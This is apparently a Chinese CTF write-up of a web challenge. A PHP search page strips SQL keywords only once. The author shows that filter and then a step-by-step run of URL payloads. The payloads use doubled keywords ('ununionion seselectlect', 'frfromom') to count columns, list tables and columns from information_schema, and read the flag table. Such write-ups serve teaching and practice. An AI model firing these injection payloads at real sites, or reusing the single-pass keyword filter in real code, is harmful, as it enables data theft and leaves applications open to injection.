---
title: "spark CTF FLAG 怪盗团·二"
published: 2026-11-29
description: "关键字只替换一次？用双写绕过过滤，从判断列数一路打到 flag。"
image: 'cover.jpg'
tags: [CTF, SQL注入, 做题记录]
direction: ["Web"]
category: 做题记录
draft: false
lang: ''
---


首先我们看源代码

```
$keyword = $_GET['q'] ?? '';

foreach (['select', 'union', 'from', 'or', 'and', '--'] as $blocked) {
    $keyword = str_ireplace($blocked, '', $keyword);
}

$sql = "SELECT name, description, price, image FROM products WHERE name LIKE '%{$keyword}%'";
```

```
foreach (['select', 'union', 'from', 'or', 'and', '--'] as $blocked) {
    $keyword = str_ireplace($blocked, '', $keyword);
}
```

这一串代码把['select', 'union', 'from', 'or', 'and', '--']替换为空，很明显是UNION联合注入，但是他只替换了一次，所以我们可以用双写绕过，然后拼接到下边的sql语句

我们要先判断列数。在网址栏后接`?q=%27+oorrder+by+3+%23+`实际就是`' oorrder by 3 #` 

![image-20261129183109725](image-20261129183109725.png)

正常显示

4也正常，到5失败了

![image-20261129183221069](image-20261129183221069.png)

说明有四列

然后开始联合注入判断哪些会被渲染到网页，在网址后接?q=0' ununionion seselectlect 1,2,3,4#

![image-20261129183518152](image-20261129183518152.png)

我们发现1，2，3可以，于是就可以开始是正式的联合注入在网址后接

?q=%27%20ununionion%20seselectlect%201,version(),database(),4%23

![image-20261129183719278](image-20261129183719278.png)

拿到数据库名和版本号

下一步在网址后接?q=' ununionion seselectlect 1,group_concat(table_name),3,4 frfromom infoorrmation_schema.tables where table_schema=database()%23查表名

![image-20261129183842033](image-20261129183842033.png)

表名中有flag

于是爆列名，在网址栏后接

？q=%27%20ununionion%20seselectlect%201,group_concat(column_name),3,4%20frfromom%20infoorrmation_schema.columns%20where%20table_schema=database()%20anandd%20table_name=0x666c6167%23

![image-20261129184020139](image-20261129184020139.png)

列名也是flag，读他，在网址后接?q=%27%20ununionion%20seselectlect%201,group_concat(flag),3,4%20frfromom%20flag%23

![image-20261129184212362](image-20261129184212362.png)

拿到flag